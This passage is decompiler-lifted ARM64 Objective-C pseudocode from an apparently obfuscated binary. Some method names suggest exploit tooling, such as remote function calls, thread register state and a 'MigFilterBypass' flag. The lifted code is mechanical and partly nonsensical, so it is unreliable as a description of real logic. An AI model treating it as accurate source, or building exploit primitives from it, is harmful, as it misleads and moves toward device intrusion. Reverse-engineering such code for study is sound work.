    uint64_t t_e288 = sub_1013d77c4(r_e280, *(uint64_t *)(0x102083000 + 0xec8), 0x33d, (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80, 0x10, 0xd5);  /* 0x1013de288 */
    *(uint64_t *)(frame + 0x4a4) = t_e288;  /* 0x1013de28c */
    goto *(dispatch_101fa6260[t_e288]);  /* table 101fa6260, 64 entries; first: 0x1013de2a0, 0x1013de36c, 0x1013de2bc, 0x1013de2e4, 0x1013de318, 0x1013de360 ... */  /* 0x1013de29c */
    *(uint64_t *)(frame + 0x494) = ((r_e1fc - 0x1) == 0x0 ? 1 : 0);  /* 0x1013de2a8 */
    if (((r_e1fc - 0x1) == 0x0 ) goto L_1013de2e4;  /* 0x1013de2b8 */
    goto L_1013de2bc;  /* 0x1013de2b8 */
    *(uint64_t *)(frame + 0x4c4) = ((*(uint64_t *)(*(uint64_t *)(0x1 + 0x10))) == r_dbe0 ? 1 : 0);  /* 0x1013de2d0 */
    if (((*(uint64_t *)(*(uint64_t *)(0x1 + 0x10))) == r_dbe0 ) goto L_1013de274;  /* 0x1013de2e0 */
    goto L_1013de354;  /* 0x1013de2e0 */
    id r_e2f8 = [t_e1dc countByEnumeratingWithState:0x1 objects:(frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 count:0x10];  /* 0x1013de2f8 */
    *(uint64_t *)(frame + 0x484) = (r_e2f8 == 0x0 ? 1 : 0);  /* 0x1013de304 */
    if ((r_e2f8 == 0x0 ) goto L_1013de360;  /* 0x1013de314 */
    goto L_1013de318;  /* 0x1013de314 */
    *(uint64_t *)(frame + 0x4c4) = ((*(uint64_t *)(*(uint64_t *)(0x1 + 0x10))) == r_dbe0 ? 1 : 0);  /* 0x1013de33c */
    if (((*(uint64_t *)(*(uint64_t *)(0x1 + 0x10))) == r_dbe0 ) goto L_1013de274;  /* 0x1013de350 */
    goto L_1013de354;  /* 0x1013de350 */
    _objc_enumerationMutation(t_e1dc, @selector(countByEnumeratingWithState:objects:count:), 0x1);  /* 0x1013de358 */
    goto L_1013de274;  /* 0x1013de35c */
L_1013de360:;
    _objc_release(t_e1dc);  /* 0x1013de364 */
    goto L_1013de3ac;  /* 0x1013de368 */
L_1013de36c:;
    _objc_release(t_e1dc);  /* 0x1013de370 */
    uint64_t t_e380 = sub_1013d77c4(0x8008ac96013cad88, *(uint64_t *)(0x102083000 + 0xec8), 0x1, (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80, 0x10, 0xd5);  /* 0x1013de380 */
    *(uint64_t *)(frame + 0x464) = t_e380;  /* 0x1013de384 */
    goto *(dispatch_101fa6290[t_e380]);  /* table 101fa6290, 64 entries; first: 0x1013de398, 0x1013de3ac, 0x1013de410, 0x1013de81c, 0x1013dec4c, 0x1013deb78 ... */  /* 0x1013de394 */
    *(uint64_t *)(0x101fa2ae0 + 0xe68) = *(uint64_t *)(0x102083000 + 0xec8);  /* 0x1013de3a4 */
L_1013de3ac:;
    _memcpy((r_e2f8 - 0x1) + 0x60, 0x101fa2b20, 0x110);  /* 0x1013de3c0 */
    /* 0x1013de3c4: movi v0.2d, #0000000000000000 */
    *(uint64_t *)(0x102083000) = q0;  /* 0x1013de3cc */
    *(uint64_t *)(0x102083000 + 0x8) = q0;  /* 0x1013de3cc */
    *(uint64_t *)(0x102083000 + 0x20) = q0;  /* 0x1013de3d0 */
    *(uint64_t *)(0x102083000 + 0x28) = q0;  /* 0x1013de3d0 */
    uint64_t t_e3d8 = (uint64_t)_objc_retain(*(uint64_t *)((r_e2f8 - 0x1) + 0xe58));  /* 0x1013de3d8 */
    id r_e3f0 = [t_e3d8 countByEnumeratingWithState:0x102083000 objects:0x101fa2ae0 count:0x10];  /* 0x1013de3f0 */
    *(uint64_t *)(frame + 0x444) = (r_e3f0 == 0x0 ? 1 : 0);  /* 0x1013de3fc */
    if ((r_e3f0 == 0x0 ) goto L_1013de81c;  /* 0x1013de40c */
    goto L_1013de410;  /* 0x1013de40c */
    *(uint64_t *)(frame + 0x414) = ((*(uint64_t *)(0)) == (frame + 0x0) - 0x160 - 0x40 - 0x80 ? 1 : 0);  /* 0x1013de438 */
    if (((*(uint64_t *)(0)) == (frame + 0x0) - 0x160 - 0x40 - 0x80 ) goto L_1013deb78;  /* 0x1013de448 */
    goto L_1013dec4c;  /* 0x1013de448 */
    *(uint16_t *)(0x101fa2ae0 + 0x10) = 0;  /* 0x1013de450 */
L_1013de454:;
    uint64_t t_e468 = sub_1013e5cc4((*(uint32_t *)(0x1020f884c)) + (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x110 - 0x10, @selector(countByEnumeratingWithState:objects:count:), 0x102083000, 0x101fa2ae0, 0x10, 0xd5);  /* 0x1013de468 */
    *(uint64_t *)(0x101fa2ae0 + 0xe40) = t_e468;  /* 0x1013de470 */
    *(uint64_t *)(frame + 0x244) = (t_e468 < 0x1 ? 1 : 0);  /* 0x1013de47c */
    if ((t_e468 < 0x1 ) goto L_1013de538;  /* 0x1013de48c */
    goto L_1013de490;  /* 0x1013de48c */
    *(uint64_t *)(frame + 0x224) = 0x3c;  /* 0x1013de498 */
    goto L_1013e0290;  /* dispatch[60] */  /* 0x1013de4a8 */
    *(uint8_t *)(0x101fa2ae0 + 0x198) = 0x1;  /* 0x1013de4b8 */
    *(uint64_t *)(0x101fa2ae0 + 0x1a0) = 0;  /* 0x1013de4bc */
    uint64_t t_e4d4 = (uint64_t)_calloc(0x1, 0x1);  /* 0x1013de4d4 */
    *(uint64_t *)(frame + 0x214) = (t_e4d4 == 0x0 ? 1 : 0);  /* 0x1013de4e0 */
    if ((t_e4d4 == 0x0 ) goto L_1013de534;  /* 0x1013de4f0 */
    goto L_1013de4f4;  /* 0x1013de4f0 */
    id r_e510 = [0x101fa2ae0 yR2kL6vP9d:r_e3f0 - 0x1 from:t_e4d4 size:0x1];  /* 0x1013de510 */
    _free(t_e4d4);  /* 0x1013de51c */
    *(uint64_t *)(frame + 0x204) = r_e510;  /* 0x1013de520 */
    goto *(dispatch_101fa63e0[r_e510]);  /* table 101fa63e0, 64 entries; first: 0x1013de534, 0x1013de63c, 0x1013de5c4, 0x1013de664, 0x1013de5e0, 0x1013de628 ... */  /* 0x1013de530 */
    goto L_1013de664;  /* 0x1013de534 */
L_1013de538:;
    goto L_1013de98c;  /* 0x1013de538 */
L_1013de53c:;
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x110) = 0;  /* 0x1013de54c */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x110 + 0x8) = *(uint64_t *)(*(uint64_t *)(0x101931000 + 0x148));  /* 0x1013de54c */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x110 + 0x10) = 0xffffffff;  /* 0x1013de560 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x110 + 0x18) = 0xffffffff;  /* 0x1013de560 */
    id r_e594 = [r_e510 uC8rV4kN2s:0xffffffff functionName:0x201fa1fff functionPointer:*(uint64_t *)(0x101931000 + 0xd0) args:(frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x110 argCount:0xffffffff];  /* 0x1013de594 */
    *(uint64_t *)(r_e510 + 0xe48) = r_e594;  /* 0x1013de598 */
    *(uint8_t *)(r_e510 + 0x198) = 0;  /* 0x1013de59c */
    *(uint64_t *)(r_e510 + 0x1a0) = 0;  /* 0x1013de5a0 */
    *(uint64_t *)(frame + 0x1b4) = ((r_e594 + 0xffffffff) < 0xffffffff ? 1 : 0);  /* 0x1013de5b0 */
    if (((r_e594 + 0xffffffff) < 0xffffffff ) goto L_1013de664;  /* 0x1013de5c0 */
    goto L_1013de5c4;  /* 0x1013de5c0 */
    *(uint64_t *)(frame + 0x194) = 0x8c;  /* 0x1013de5cc */
    goto *(dispatch_101fa2ae0[0x8c]);  /* table 101fa2ae0, 64 entries; first: 0x1013bcce0, 0x1013bcce8, 0x1013bce3c, 0x1013bcf64, 0x1013bcfbc, 0x1013bcff0 ... */  /* 0x1013de5dc */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40) = r_e594;  /* 0x1013de5e4 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 + 0x8) = 0;  /* 0x1013de5e4 */
    *(uint64_t *)((frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 + 0x10) = *(uint64_t *)(*(uint64_t *)(0x101931000 + 0x148));  /* 0x1013de5f4 */
    id r_e624 = [0x101fa2ae0 uC8rV4kN2s:0xffffffff functionName:0x201fa1fff functionPointer:*(uint64_t *)(0x101931000 + 0xc0) args:(frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 argCount:0xffffffff];  /* 0x1013de624 */
    *(uint8_t *)(0x101fa2ae0 + 0x1b8) = 0xffffffff;  /* 0x1013de634 */
    goto L_1013dcfb8;  /* 0x1013de638 */
L_1013de63c:;
    *(uint64_t *)(frame + 0x1b4) = 0x0;  /* 0x1013de650 */
    goto L_1013de5c4;  /* dispatch[0] */  /* 0x1013de660 */
L_1013de664:;
    *(uint64_t *)(0x101fa2ae0 + 0xe48) = 0;  /* 0x1013de668 */
    *(uint8_t *)(0x101fa2ae0 + 0x198) = 0;  /* 0x1013de66c */
    *(uint64_t *)(0x101fa2ae0 + 0x1a0) = 0;  /* 0x1013de670 */
    goto L_1013deae0;  /* 0x1013de67c */
L_1013de680:;
    id r_e690 = objc_msgSend(0x102083000, t_e4d4);  /* 0x1013de690 */
    uint64_t t_e694 = sub_1013d2ae8(r_e690, t_e4d4, 0xffffffff, 0x201fa1fff, *(uint64_t *)(0x101931000 + 0xc0), (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40);  /* 0x1013de694 */
    id r_e6a0 = objc_msgSend(0x102083000, t_e4d4);  /* 0x1013de6a0 */
    uint64_t t_e6a4 = sub_1013e0f30(r_e6a0, t_e4d4, 0xffffffff, 0x201fa1fff, *(uint64_t *)(0x101931000 + 0xc0), (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40);  /* 0x1013de6a4 */
    *(uint64_t *)(frame + 0x544) = 0x0;  /* 0x1013de6b0 */
    goto L_1013de6c4;  /* dispatch[0] */  /* 0x1013de6c0 */
    *(uint64_t *)(frame + 0x564) = ((*(uint64_t *)(*(uint64_t *)(0x0 + 0x10))) == t_e3d8 ? 1 : 0);  /* 0x1013de6d8 */
    if (((*(uint64_t *)(*(uint64_t *)(0x0 + 0x10))) == t_e3d8 ) goto L_1013de680;  /* 0x1013de6e8 */
    goto L_1013de754;  /* 0x1013de6e8 */
    id r_e700 = [r_e510 countByEnumeratingWithState:0x0 objects:(frame + 0x0) - 0x160 - 0x40 - 0x80 count:0xffffffff];  /* 0x1013de700 */
    *(uint64_t *)(frame + 0x534) = (r_e700 == 0xffffffff ? 1 : 0);  /* 0x1013de70c */
    if ((r_e700 == 0xffffffff ) goto L_1013de760;  /* 0x1013de71c */
    goto L_1013de720;  /* 0x1013de71c */
    *(uint64_t *)(frame + 0x564) = ((*(uint64_t *)(*(uint64_t *)(0x0 + 0x10))) == t_e3d8 ? 1 : 0);  /* 0x1013de740 */
    if (((*(uint64_t *)(*(uint64_t *)(0x0 + 0x10))) == t_e3d8 ) goto L_1013de680;  /* 0x1013de750 */
    goto L_1013de754;  /* 0x1013de750 */
    _objc_enumerationMutation(r_e510, @selector(countByEnumeratingWithState:objects:count:), 0x0);  /* 0x1013de758 */
    goto L_1013de680;  /* 0x1013de75c */
L_1013de760:;
    _objc_release(r_e510);  /* 0x1013de764 */
    goto L_1013de98c;  /* 0x1013de768 */
L_1013de76c:;
    id r_e780 = [0x101fa2ae0 jF8qR2vL5c:*(uint32_t *)(frame + 0x7c) forThread:0 useMigFilterBypass:0x33d];  /* 0x1013de780 */
    *(uint64_t *)(frame + 0x294) = r_e780;  /* 0x1013de784 */
    goto *(dispatch_101fa6390[r_e780]);  /* table 101fa6390, 64 entries; first: 0x1013de798, 0x1013de79c, 0x1013de7f0, 0x1013de7f4, 0x1013de490, 0x1013de538 ... */  /* 0x1013de794 */
    goto L_1013de98c;  /* 0x1013de798 */
L_1013de79c:;
    id r_e7d0 = objc_msgSend(0x101fa2ae0, r_e700 - 0xffffffff);  /* 0x1013de7d0 */
    *(uint64_t *)(frame + 0x274) = (r_e7d0 == 0xffffffff ? 1 : 0);  /* 0x1013de7dc */
    if ((r_e7d0 == 0xffffffff ) goto L_1013de7f4;  /* 0x1013de7ec */
    goto L_1013de7f0;  /* 0x1013de7ec */
    goto L_1013de98c;  /* 0x1013de7f0 */
L_1013de7f4:;
    *(uint16_t *)((r_e700 - 0xffffffff) + 0x10) = 0xffffffff;  /* 0x1013de7f8 */
    [r_e700 - 0xffffffff wQ2mV7cJ5x:(r_e700 - 0xffffffff) + 0xffffffff];  /* 0x1013de80c */
    *(uint64_t *)((r_e700 - 0xffffffff) + 0xe68) = *(uint64_t *)((r_e700 - 0xffffffff) + 0xe60);  /* 0x1013de814 */
    goto L_1013de454;  /* 0x1013de818 */
L_1013de81c:;
    _objc_release(t_e3d8);  /* 0x1013de820 */
    uint64_t t_e83c = sub_10100cb50(*(uint32_t *)(frame + 0xa4), r_e510, 0xffffffff, 0xffffffff, *(uint64_t *)(0x101931000 + 0x138), (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160);  /* 0x1013de83c */
    *(uint64_t *)(frame + 0x3d4) = t_e83c;  /* 0x1013de840 */
    goto *(dispatch_101fa62e0[t_e83c]);  /* table 101fa62e0, 64 entries; first: 0x1013de888, 0x1013de854, 0x1013de888, 0x1013de854, 0x1013de908, 0x1013de90c ... */  /* 0x1013de850 */
    uint64_t t_e85c = sub_10100cb8c(r_e510, r_e510 + 0xffffffff, 0xffffffff, 0xffffffff, *(uint64_t *)(0x101931000 + 0x138), (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160);  /* 0x1013de85c */
    uint64_t t_e870 = sub_10100cb50(*(uint32_t *)(frame + 0xa4), r_e510, 0xffffffff, 0xffffffff, *(uint64_t *)(0x101931000 + 0x138), (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160);  /* 0x1013de870 */
    *(uint64_t *)(frame + 0x3b4) = t_e870;  /* 0x1013de874 */
    goto *(dispatch_101fa62f0[t_e870]);  /* table 101fa62f0, 64 entries; first: 0x1013de888, 0x1013de854, 0x1013de908, 0x1013de90c, 0x1013de944, 0x1013de98c ... */  /* 0x1013de884 */
    uint64_t t_e898 = sub_101418ed8(*(uint64_t *)((*(uint32_t *)(frame + 0xa4)) + 0x8), r_e510, 0xffffffff, 0xffffffff, *(uint64_t *)(0x101931000 + 0x138), (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160);  /* 0x1013de898 */
    *(uint64_t *)((*(uint32_t *)(frame + 0xa4)) + 0x190) = t_e898;  /* 0x1013de89c */
    *(uint64_t *)((*(uint32_t *)(frame + 0xa4)) + 0x178) = 0xffffffff;  /* 0x1013de8a8 */
    *(uint64_t *)((*(uint32_t *)(frame + 0xa4)) + 0x180) = 0xffffffff;  /* 0x1013de8a8 */
    *(uint8_t *)((*(uint32_t *)(frame + 0xa4)) + 0x170) = 0xffffffff;  /* 0x1013de8b0 */
    _memcpy(0x102083000, 0x1fffffffe, 0xffffffff);  /* 0x1013de8c4 */
    id r_e8e4 = [*(uint32_t *)(frame + 0xa4) mN4xK7pD9s:*(uint64_t *)((*(uint32_t *)(frame + 0xa4)) + 0xe68) withState:0x102083000 pc:0xffffffff lr:0xffffffff];  /* 0x1013de8e4 */
    uint64_t t_e8f0 = sub_10100cb8c(0xffffffff, 0x102083000, *(uint64_t *)((*(uint32_t *)(frame + 0xa4)) + 0xe68), 0x102083000, 0xffffffff, 0xffffffff);  /* 0x1013de8f0 */
    *(uint64_t *)(frame + 0x3a4) = t_e8f0;  /* 0x1013de8f4 */
    goto *(dispatch_101fa6300[t_e8f0]);  /* table 101fa6300, 64 entries; first: 0x1013de908, 0x1013de90c, 0x1013de944, 0x1013de98c, 0x1013de98c, 0x1013de99c ... */  /* 0x1013de904 */
    goto L_1013de98c;  /* 0x1013de908 */
L_1013de90c:;
    uint64_t t_e91c = sub_1013e0310(t_e8f0, 0x102083000, *(uint64_t *)((*(uint32_t *)(frame + 0xa4)) + 0xe68), 0x102083000, 0xffffffff, 0xffffffff);  /* 0x1013de91c */
    *(uint64_t *)(frame + 0x384) = (t_e91c == 0xffffffff ? 1 : 0);  /* 0x1013de930 */
    if ((t_e91c == 0xffffffff ) goto L_1013de98c;  /* 0x1013de940 */
    goto L_1013de944;  /* 0x1013de940 */
    id r_e96c = objc_msgSend(0x101fa2ae0, *(uint32_t *)(frame + 0xa4));  /* 0x1013de96c */
    *(uint64_t *)(frame + 0x374) = (r_e96c == 0x123456789abcffff ? 1 : 0);  /* 0x1013de978 */
    if ((r_e96c == 0x123456789abcffff ) goto L_1013de99c;  /* 0x1013de988 */
    goto L_1013de98c;  /* 0x1013de988 */
L_1013de98c:;
    goto L_1013deae0;  /* 0x1013de998 */
L_1013de99c:;
    uint64_t t_e9ac = sub_1013bc880(0x8008ac96013cad88, 0xffffffff, 0xffffffff, 0x201fa1fff, t_e91c, (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80);  /* 0x1013de9ac */
    *(uint64_t *)(frame + 0x354) = (t_e9ac == 0xffffffff ? 1 : 0);  /* 0x1013de9b8 */
    if ((t_e9ac == 0xffffffff ) goto L_1013de98c;  /* 0x1013de9c8 */
    goto L_1013de9cc;  /* 0x1013de9c8 */
    uint64_t t_e9d0 = sub_1013e0430(t_e9ac, 0xffffffff, 0xffffffff, 0x201fa1fff, t_e91c, (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x40 - 0x80);  /* 0x1013de9d0 */
    *(uint64_t *)(frame + 0x334) = (t_e9d0 == 0xffffffff ? 1 : 0);  /* 0x1013de9dc */
    if ((t_e9d0 == 0xffffffff ) goto L_1013deae8;  /* 0x1013de9ec */
    goto L_1013de9f0;  /* 0x1013de9ec */
    *(uint64_t *)(*(uint64_t *)(frame + 0xd0)) = (r_e510 & 0xffffffff) - 0xffffffff;  /* 0x1013dea00 */
    *(uint64_t *)((*(uint64_t *)(frame + 0xd0)) + 0x8) = 0;  /* 0x1013dea00 */
    *(uint64_t *)((*(uint64_t *)(frame + 0xd0)) + 0x18) = 0x0;  /* 0x1013dea10 */
    id r_ea30 = objc_msgSend(t_e9ac, *(uint32_t *)(frame + 0xa4));  /* 0x1013dea30 */
    id r_ea48 = [t_e9ac objectAtIndexedSubscript:(r_e510 & 0xffffffff) - 0xffffffff];  /* 0x1013dea48 */
    uint64_t t_ea50 = (uint64_t)_objc_retainAutoreleasedReturnValue(r_ea48);  /* 0x1013dea50 */
    id r_ea60 = [t_ea50 dV2nQ5yH9b:(r_e510 & 0xffffffff) - 0xffffffff];  /* 0x1013dea60 */
    _objc_release(t_ea50);  /* 0x1013dea6c */
    /* 0x1013dea74: ccmp x22, #0, #4, eq */
    *(uint64_t *)(frame + 0x314) = (r_ea30 != 0x0 ? 1 : 0);  /* 0x1013dea7c */
    if ((r_ea30 != 0x0 ) goto L_1013deaec;  /* 0x1013dea8c */
    goto L_1013dea90;  /* 0x1013dea8c */
    uint64_t t_ea9c = (uint64_t)_strcmp(@selector(countByEnumeratingWithState:objects:count:), 0x101fa2000);  /* 0x1013dea9c */
    *(uint64_t *)(frame + 0x304) = (t_ea9c == 0x0 ? 1 : 0);  /* 0x1013deaa8 */
    if ((t_ea9c == 0x0 ) goto L_1013deabc;  /* 0x1013deab8 */
    goto L_1013de44c;  /* 0x1013deab8 */
    id r_ead0 = objc_msgSend((r_e510 & 0xffffffff) - 0xffffffff, 0xffffffff);  /* 0x1013dead0 */
L_1013deae0:;
    [(r_e510 & 0xffffffff) - 0xffffffff zN6cJ2wR8h:0x101fa2000];  /* 0x1013deae0 */
    goto L_1013dcfb4;  /* 0x1013deae4 */
L_1013deae8:;
    goto L_1013de98c;  /* 0x1013deae8 */
L_1013deaec:;
    id r_eb1c = objc_msgSend(0x101fa2ae0, *(uint32_t *)(frame + 0xa4));  /* 0x1013deb1c */
    *(uint64_t *)(frame + 0x2d4) = (r_eb1c == 0x0 ? 1 : 0);  /* 0x1013deb28 */
    if ((r_eb1c == 0x0 ) goto L_1013deb74;  /* 0x1013deb38 */
    goto L_1013deb3c;  /* 0x1013deb38 */
    uint64_t t_eb4c = sub_1013bdff8(*(uint64_t *)(r_ea30 + 0x8), r_eb1c, 0x0, 0x101fa2000, *(uint64_t *)(0x101931000 + 0x100), (frame + 0x0) - 0x160);  /* 0x1013deb4c */
    *(uint64_t *)(r_ea30 + 0xe60) = t_eb4c;  /* 0x1013deb50 */
    *(uint64_t *)(frame + 0x2b4) = (t_eb4c == 0x0 ? 1 : 0);  /* 0x1013deb5c */
    if ((t_eb4c == 0x0 ) goto L_1013deb70;  /* 0x1013deb6c */
    goto L_1013de76c;  /* 0x1013deb6c */
    goto L_1013de98c;  /* 0x1013deb70 */
L_1013deb74:;
    goto L_1013de98c;  /* 0x1013deb74 */
L_1013deb78:;
    id r_eb88 = objc_msgSend(r_eb1c, *(uint32_t *)(frame + 0xa4));  /* 0x1013deb88 */
    uint64_t t_eb8c = sub_1013d2ae8(r_eb88, *(uint32_t *)(frame + 0xa4), 0x0, 0x101fa2000, *(uint64_t *)(0x101931000 + 0x100), (frame + 0x0) - 0x160);  /* 0x1013deb8c */
    id r_eb98 = objc_msgSend(r_eb1c, *(uint32_t *)(frame + 0xa4));  /* 0x1013deb98 */
    uint64_t t_eb9c = sub_1013e0f30(r_eb98, *(uint32_t *)(frame + 0xa4), 0x0, 0x101fa2000, *(uint64_t *)(0x101931000 + 0x100), (frame + 0x0) - 0x160);  /* 0x1013deb9c */
    *(uint64_t *)(frame + 0x3f4) = ((r_e510 & 0xffffffff) - 0xffffffff == t_ea50 ? 1 : 0);  /* 0x1013deba8 */
    if (((r_e510 & 0xffffffff) - 0xffffffff == t_ea50 ) goto L_1013debe4;  /* 0x1013debb8 */
    goto L_1013debbc;  /* 0x1013debb8 */
    *(uint64_t *)(frame + 0x414) = ((*(uint64_t *)(*(uint64_t *)(r_ea30 + 0x10))) == (frame + 0x0) - 0x160 - 0x40 - 0x80 ? 1 : 0);  /* 0x1013debd0 */
    if (((*(uint64_t *)(*(uint64_t *)(r_ea30 + 0x10))) == (frame + 0x0) - 0x160 - 0x40 - 0x80 ) goto L_1013deb78;  /* 0x1013debe0 */
    goto L_1013dec4c;  /* 0x1013debe0 */
    id r_ebf8 = [t_e3d8 countByEnumeratingWithState:r_ea30 objects:0x101fa2ae0 count:0x0];  /* 0x1013debf8 */
    *(uint64_t *)(frame + 0x3e4) = (r_ebf8 == 0x0 ? 1 : 0);  /* 0x1013dec04 */
    if ((r_ebf8 == 0x0 ) goto L_1013de81c;  /* 0x1013dec14 */
    goto L_1013dec18;  /* 0x1013dec14 */
    *(uint64_t *)(frame + 0x414) = ((*(uint64_t *)(*(uint64_t *)(r_ea30 + 0x10))) == (frame + 0x0) - 0x160 - 0x40 - 0x80 ? 1 : 0);  /* 0x1013dec38 */
    if (((*(uint64_t *)(*(uint64_t *)(r_ea30 + 0x10))) == (frame + 0x0) - 0x160 - 0x40 - 0x80 ) goto L_1013deb78;  /* 0x1013dec48 */
    goto L_1013dec4c;  /* 0x1013dec48 */
    _objc_enumerationMutation(t_e3d8, @selector(countByEnumeratingWithState:objects:count:), r_ea30);  /* 0x1013dec50 */
    goto L_1013deb78;  /* 0x1013dec54 */
}

@end